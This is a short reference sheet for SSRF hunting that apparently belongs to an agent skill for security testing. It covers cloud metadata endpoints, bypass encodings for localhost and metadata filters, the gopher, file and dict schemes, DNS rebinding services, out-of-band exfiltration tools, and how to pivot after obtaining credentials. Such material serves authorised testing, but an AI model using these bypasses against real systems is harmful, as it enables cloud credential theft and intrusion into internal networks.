# ssrf-hunt — Reference: targets, bypasses, metadata, tools

Load on demand. OWASP A10:2021 SSRF (2025: folded under A01/A05 exposure), CWE-918.

## High-value internal targets

- Cloud metadata: AWS `169.254.169.254/latest/meta-data/` (+ IMDSv2 PUT token flow), GCP `metadata.google.internal` (header `Metadata-Flavor: Google`), Azure `169.254.169.254/metadata/instance?api-version=2021-02-01`.
- Local services: `127.0.0.1:80/8080/8000/8888/9200/6379/11211/2375`, `[::1]`.
- Internal admin panels / actuator (`/actuator`, `/console`, `/manager/html`).

## Filter bypass cheat sheet

| Block | Bypass |
|---|---|
| `127.0.0.1` string | `127.1`, `2130706433`, `0x7f000001`, `0177.0.0.1`, `127.0.0.1.nip.io`, `localhost`, `0.0.0.0`, `[::1]` |
| `169.254.169.254` string | `2852039166`, `0xa9fea9fe`, `169.254.169.254.nip.io` |
| Scheme allowlist | `gopher://`, `file://`, `dict://`, redirect 302 to internal |
| URL parser vs filter mismatch | `http://trusted.com@127.0.0.1/`, backslash variants, `#@` tricks (Orange Tsai parser research) |
| DNS-level | rebinding via rbndr.us / 1u.ms (controlled TTL) |

## Tools

| Tool | Role |
|---|---|
| Burp Collaborator / interactsh / webhook.site | OOB confirmation + blind-SSRF exfil |
| ffuf | fuzz URL params with internal-target wordlists (low rate) |
| PayloadsAllTheThings SSRF | bypass wordlists |
| curl | manual confirmation of reflected responses |

## Severity hints

Blind SSRF (no reflection) = medium/low; internal service enumeration = high; cloud metadata credentials = critical. Always redact tokens in evidence.

## Cloud metadata — modern notes (2024+)

- **AWS IMDSv2**: token flow = `PUT /latest/api/token` with header `X-aws-ec2-metadata-token-ttl-seconds: 21600`, then GET with `X-aws-ec2-metadata-token: <t>`. SSRF must support PUT + custom headers (curl `-X PUT -H ...`). IMDSv2 bypass classes seen in the wild: redirects that downgrade to IMDSv1, proxies that strip the token requirement, header-injection SSRF. Always test IMDSv1 path too.
- **GCP**: `http://metadata.google.internal/computeMetadata/v1/` requires header `Metadata-Flavor: Google`.
- **Azure**: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` requires header `Metadata: true`.
- **DNS rebinding** (rbndr.us / 1u.ms) defeats IP-allowlist filters that resolve the hostname twice.
- After creds: pivot to internal services (Redis via gopher://, admin panels) — that pivot is a `chain-hunt` input.

## Best-in-field reading

See `../RESOURCES.md` (this family).
